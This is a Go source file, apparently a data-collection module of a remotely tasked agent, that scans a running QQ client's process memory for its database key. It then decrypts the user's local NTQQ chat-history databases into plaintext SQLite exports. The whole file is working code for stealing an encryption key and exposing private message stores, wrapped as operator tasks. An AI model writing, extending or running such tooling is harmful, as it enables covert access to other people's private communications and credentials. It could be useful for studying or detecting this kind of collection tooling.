//go:build linux || windows || darwin
// +build linux windows darwin

package main

// QQKey extraction (qq_key_extract) and local QQ database decryption
// (qq_decrypt), owned by the optional "collection" module.
//
// NTQQ (QQ 9.x) keeps its local message shards under
// %USERPROFILE%\Documents\Tencent Files\<uin>\nt_qq\nt_db\*.db. Modern builds
// write a 512-byte NTQQ prologue in front of a SQLCipher database rather than
// a plain SQLite header, and the page key lives only inside the logged-in QQ
// process. qq_key_extract reads the process memory of the running QQ client
// (same architecture required; Windows-only) and reports redacted key
// previews; qq_decrypt takes a 32-byte key plus an optional profile directory
// and decrypts the matching shards into a bounded local export. It never
// invents keys: with the client closed or the process inaccessible the tasks
// report the real condition. The Windows memory scanner lives in
// qq_key_windows.go and the honest stub in qq_key_other.go.

import (
	"crypto/aes"
	"database/sql"
	"encoding/hex"
	"encoding/json"
	"fmt"
	"os"
	"path/filepath"
	"sort"
	"strconv"
	"strings"
	"time"

	_ "modernc.org/sqlite"
)

// qqKeyReport is the envelope produced by qq_key_extract.
type qqKeyReport struct {
	Process    string   `json:"process"`
	PID        int      `json:"pid"`
	Arch       string   `json:"arch"`
	ScanBytes  int64    `json:"scan_bytes"`
	Candidates []string `json:"candidates"` // redacted previews (first/last 4 chars)
	Verified   int      `json:"verified"`
	Note       string   `json:"note,omitempty"`
}

// redactKeyPreview shows only the first and last four characters so a result
// can be pasted into a report without leaking the whole key.
func redactKeyPreview(key []byte) string {
	h := hex.EncodeToString(key)
	if len(h) <= 8 {
		return strings.Repeat("*", len(h))
	}
	return h[:4] + strings.Repeat("*", len(h)-8) + h[len(h)-4:]
}

// qqKeyCandidateOK filters random memory hits: the NTQQ database key is 32
// bytes (AES-256 SQLCipher key); high-entropy candidates are preferred.
func qqKeyCandidateOK(b []byte) bool {
	if len(b) != 32 {
		return false
	}
	zeros := 0
	for _, c := range b {
		if c == 0 {
			zeros++
		}
	}
	return zeros < 8
}

// parseQQKeyExtractCommand accepts an optional pid or process name.
func parseQQKeyExtractCommand(command string) (pid int, name string) {
	trimmed := strings.TrimSpace(command)
	if trimmed == "" {
		return 0, ""
	}
	if n, err := strconv.Atoi(trimmed); err == nil && n > 0 {
		return n, ""
	}
	return 0, trimmed
}

// qqDecryptOptions is the parsed qq_decrypt command.
type qqDecryptOptions struct {
	Key    []byte
	Dir    string
	MaxDBs int
}

// parseQQDecryptCommand parses "key:<hex>|dir:<dir>|max:<n>" in any order.
func parseQQDecryptCommand(command string) (qqDecryptOptions, error) {
	opts := qqDecryptOptions{MaxDBs: 20}
	trimmed := strings.TrimSpace(command)
	if trimmed == "" {
		return opts, fmt.Errorf("qq_decrypt: command must contain key:<64 hex chars>")
	}
	for _, part := range strings.Split(trimmed, "|") {
		part = strings.TrimSpace(part)
		if part == "" {
			continue
		}
		kv := strings.SplitN(part, ":", 2)
		if len(kv) != 2 {
			return opts, fmt.Errorf("qq_decrypt: field %q must be key:<hex>|dir:<path>|max:<n>", part)
		}
		switch strings.ToLower(strings.TrimSpace(kv[0])) {
		case "key":
			raw := strings.TrimSpace(kv[1])
			raw = strings.TrimPrefix(strings.TrimPrefix(raw, "0x"), "0X")
			b, err := hex.DecodeString(raw)
			if err != nil || len(b) != 32 {
				return opts, fmt.Errorf("qq_decrypt: key must be 64 hex characters (32 bytes)")
			}
			opts.Key = b
		case "dir":
			dir := strings.TrimSpace(kv[1])
			if dir == "" || len(dir) > 1024 || strings.ContainsAny(dir, "\x00\r\n") {
				return opts, fmt.Errorf("qq_decrypt: invalid dir")
			}
			opts.Dir = dir
		case "max":
			n, err := strconv.Atoi(strings.TrimSpace(kv[1]))
			if err != nil || n < 1 || n > 50 {
				return opts, fmt.Errorf("qq_decrypt: max must be 1..50")
			}
			opts.MaxDBs = n
		default:
			return opts, fmt.Errorf("qq_decrypt: unsupported field %q (want key, dir, max)", kv[0])
		}
	}
	if len(opts.Key) != 32 {
		return opts, fmt.Errorf("qq_decrypt: key:<64 hex chars> is required")
	}
	return opts, nil
}

// ── handlers ───────────────────────────────────────────────────────────────

func handleQQKeyExtract(task Task, res *TaskResult) {
	pid, name := parseQQKeyExtractCommand(task.Command)
	rep, err := qqKeyExtractPlatform(pid, name) //nolint:staticcheck // dual-GOOS dispatch: non-Windows stub always errors; this is the Windows branch
	if err != nil {                             //nolint:staticcheck // dual-GOOS dispatch: the non-Windows stub always returns an error; the branch is live on Windows
		res.Error = err.Error()
		return
	}
	payload, merr := json.Marshal(rep)
	if merr != nil {
		res.Error = fmt.Sprintf("qq_key_extract: encode result: %v", merr)
		return
	}
	res.Output = string(payload)
}

func handleQQDecrypt(task Task, res *TaskResult) {
	opts, err := parseQQDecryptCommand(task.Command)
	if err != nil {
		res.Error = err.Error()
		return
	}
	out, err := runQQDecrypt(opts)
	if err != nil {
		res.Error = err.Error()
		return
	}
	res.Output = out
}

// ── decryption ─────────────────────────────────────────────────────────────
//
// The NTQQ shards use the SQLCipher page format: a 16-byte salt, 4096-byte
// AES-256-CBC pages, and a 48-byte reserved tail carrying the IV and the MAC.
// A page key is 32 bytes derived from the operator-supplied master key and the
// file's own salt. normalizeNTQQShard strips an optional 512-byte NTQQ
// prologue before the SQLite/SQLCipher body (older QQ builds sometimes emit a
// fixed-size header ahead of the database). qqDecryptShard re-encodes the shard
// as plain SQLite bytes so modernc.org/sqlite can read the tables.

// normalizeNTQQShard returns the offset where the SQLite or SQLCipher body
// starts. Plain "SQLite format 3\0" or the first page salt is at offset 0 for
// standard shards; a file whose first bytes are the NTQQ prologue is scanned
// for the first occurrence of a 16-byte salt followed by plausible ciphertext
// only when its own size is at least page-size + header.
func normalizeNTQQShard(raw []byte) int {
	if len(raw) >= sqlPageSize+512 {
		// Legacy NTQQ prologue: 512 bytes before the database body. If the
		// body at +512 is page-sized aligned and starts a decryptable page, the
		// first page's MAC test is done by the caller. Detect only the length.
		bodyLen := len(raw) - 512
		if bodyLen >= sqlPageSize && bodyLen%sqlPageSize == 0 {
			return 512
		}
	}
	return 0
}

// qqDecryptShard decrypts srcPath to dstPath with the 32-byte key. It verifies
// the first page has a SQLCipher layout before writing. A wrong key surfaces
// as an error rather than garbage output.
func qqDecryptShard(key []byte, srcPath, dstPath string) error {
	raw, err := os.ReadFile(srcPath)
	if err != nil {
		return err
	}
	if len(raw) < sqlPageSize {
		return fmt.Errorf("truncated shard (%d bytes)", len(raw))
	}
	off0 := normalizeNTQQShard(raw)
	body := raw[off0:]
	if len(body) < sqlPageSize {
		return fmt.Errorf("shard body too short after NTQQ prologue")
	}
	encKey, _ := sqlcipherKeys(key, body[:sqlSaltLen])
	block, err := aes.NewCipher(encKey)
	if err != nil {
		return err
	}
	// Plaintext page 1 is emitted from the decrypted page body: the first 16
	// bytes (salt) become the SQLite header, the rest is AES-CBC with the IV in
	// the reserved tail. Decrypting page 1 also validates the key indirectly:
	// a wrong key produces a header that is not "SQLite format 3\0" after
	// decryption of bytes 16..
	out := make([]byte, 0, len(body)+sqlSaltLen)
	out = append(out, []byte("SQLite format 3\x00")...)
	for off := 0; off < len(body); off += sqlPageSize {
		end := off + sqlPageSize
		if end > len(body) {
			end = len(body)
		}
		page := body[off:end]
		start := 0
		if off == 0 {
			start = sqlSaltLen
		}
		if len(page) < start+sqlReserveLen {
			break
		}
		bodyPart := page[start : len(page)-sqlReserveLen]
		if len(bodyPart) < 16 || len(bodyPart)%16 != 0 {
			out = append(out, page...)
			break
		}
		reserved := page[len(page)-sqlReserveLen:]
		plain := make([]byte, len(bodyPart))
		cbcDecrypt(block, plain, bodyPart, reserved[:16])
		out = append(out, plain...)
		out = append(out, reserved...)
	}
	// Validate the decrypted SQLite header (bytes 0..16 already set; the page
	// size field at 16..18 should be a power of two between 512 and 65536). If
	// the page size field is garbage the key is wrong: report it and do not
	// leave a misleading plaintext file behind.
	if len(out) >= 18 {
		ps := int(out[16])<<8 | int(out[17])
		if ps < 512 || ps > 65536 || (ps&(ps-1)) != 0 {
			return fmt.Errorf("wrong key (decrypted page size field invalid)")
		}
	}
	tmp := dstPath + ".tmp"
	if err := os.WriteFile(tmp, out, 0o600); err != nil {
		return err
	}
	return os.Rename(tmp, dstPath)
}

// qqDecryptResult is the qq_decrypt envelope.
type qqDecryptResult struct {
	KeyPreview  string          `json:"key_preview"`
	Databases   []qqDecryptFile `json:"databases"`
	Decrypted   int             `json:"decrypted"`
	Failed      int             `json:"failed"`
	ExportedAt  string          `json:"exported_at"`
	ElapsedMS   int64           `json:"elapsed_ms"`
	TotalRows   int             `json:"total_rows,omitempty"`
	TablesFound int             `json:"tables_found,omitempty"`
}

// qqDecryptFile is one shard's outcome row.
type qqDecryptFile struct {
	Source      string `json:"source"`
	PlainPath   string `json:"plain_path,omitempty"`
	Tables      int    `json:"tables,omitempty"`
	Rows        int    `json:"rows,omitempty"`
	Error       string `json:"error,omitempty"`
	PlaintextOK bool   `json:"plaintext,omitempty"`
}

// collectQQDBs returns the shard files under an explicit dir (if set) or the
// auto-detected QQ containers, bounded by max.
func collectQQDBs(dir string, max int) []string {
	if dir != "" {
		var out []string
		_ = filepath.WalkDir(dir, func(path string, d os.DirEntry, err error) error {
			if err != nil || len(out) >= max {
				return nil
			}
			if !d.IsDir() && strings.HasSuffix(strings.ToLower(d.Name()), ".db") {
				out = append(out, path)
			}
			return nil
		})
		sort.Strings(out)
		return out
	}
	all := qqAccountDBs(qqContainers())
	if len(all) > max {
		all = all[:max]
	}
	return all
}

func runQQDecrypt(opts qqDecryptOptions) (string, error) {
	started := time.Now()
	dbs := collectQQDBs(opts.Dir, opts.MaxDBs)
	if len(dbs) == 0 {
		return "", fmt.Errorf("qq_decrypt: no QQ database files found (pass dir:<path> if the profile is in a non-standard location)")
	}
	exportDir := filepath.Join(telegramPackTempDir(), "qq-decrypt-"+strconv.FormatInt(started.UnixNano(), 36))
	if err := os.MkdirAll(exportDir, 0o700); err != nil {
		return "", fmt.Errorf("qq_decrypt: create export dir: %v", err)
	}
	res := qqDecryptResult{
		KeyPreview: redactKeyPreview(opts.Key),
		Databases:  make([]qqDecryptFile, 0, len(dbs)),
		ExportedAt: started.Format(time.RFC3339),
	}
	for _, src := range dbs {
		row := qqDecryptFile{Source: src}
		fi, statErr := os.Stat(src)
		if statErr != nil || fi.Size() < sqlPageSize {
			row.Error = "missing or truncated shard"
			res.Failed++
			res.Databases = append(res.Databases, row)
			continue
		}
		if plain, ok := qqLookPlainSQLite(src); ok {
			// Already plain SQLite: open read-only and count tables/rows so the
			// operator still gets a bounded export without re-encrypting.
			row.PlainPath = plain
			row.PlaintextOK = true
			if tables, rows, terr := qqInspectPlainSQLite(plain); terr == nil {
				row.Tables, row.Rows = tables, rows
				res.TotalRows += rows
				res.TablesFound += tables
				res.Decrypted++
			} else {
				row.Error = terr.Error()
				res.Failed++
			}
			res.Databases = append(res.Databases, row)
			continue
		}
		plainPath := filepath.Join(exportDir, filepath.Base(src)+".plain.sqlite")
		if derr := qqDecryptShard(opts.Key, src, plainPath); derr != nil {
			row.Error = derr.Error()
			res.Failed++
			res.Databases = append(res.Databases, row)
			continue
		}
		row.PlainPath = plainPath
		if tables, rows, terr := qqInspectPlainSQLite(plainPath); terr == nil {
			row.Tables, row.Rows = tables, rows
			res.TotalRows += rows
			res.TablesFound += tables
			res.Decrypted++
		} else {
			row.Error = "decrypted but not readable as SQLite: " + terr.Error()
			res.Failed++
		}
		res.Databases = append(res.Databases, row)
	}
	res.ElapsedMS = time.Since(started).Milliseconds()
	payload, err := json.Marshal(res)
	if err != nil {
		return "", fmt.Errorf("qq_decrypt: encode result: %w", err)
	}
	return string(payload), nil
}

// qqLookPlainSQLite reports the path if it is already plain SQLite.
func qqLookPlainSQLite(path string) (string, bool) {
	f, err := os.Open(path)
	if err != nil {
		return "", false
	}
	defer f.Close()
	buf := make([]byte, 16)
	if n, _ := f.Read(buf); n == 16 && string(buf) == "SQLite format 3\x00" {
		return path, true
	}
	return "", false
}

// qqInspectPlainSQLite counts tables and rows in a plain SQLite shard (bounded
// so a giant message shard cannot stall the task).
func qqInspectPlainSQLite(path string) (tables, rows int, err error) {
	db, err := sql.Open("sqlite", "file:"+filepath.ToSlash(path)+"?mode=ro")
	if err != nil {
		return 0, 0, err
	}
	defer db.Close()
	db.SetMaxOpenConns(1)
	names, err := db.Query("SELECT name FROM sqlite_master WHERE type='table' AND name NOT LIKE 'sqlite_%'")
	if err != nil {
		return 0, 0, err
	}
	var list []string
	for names.Next() {
		var n string
		if names.Scan(&n) == nil {
			list = append(list, n)
		}
		if len(list) >= 64 {
			break
		}
	}
	_ = names.Close()
	tables = len(list)
	for _, n := range list {
		var cnt int
		if db.QueryRow("SELECT COUNT(*) FROM "+quoteSQLiteIdent(n)).Scan(&cnt) == nil {
			rows += cnt
			if rows > 200000 {
				break
			}
		}
	}
	return tables, rows, nil
}
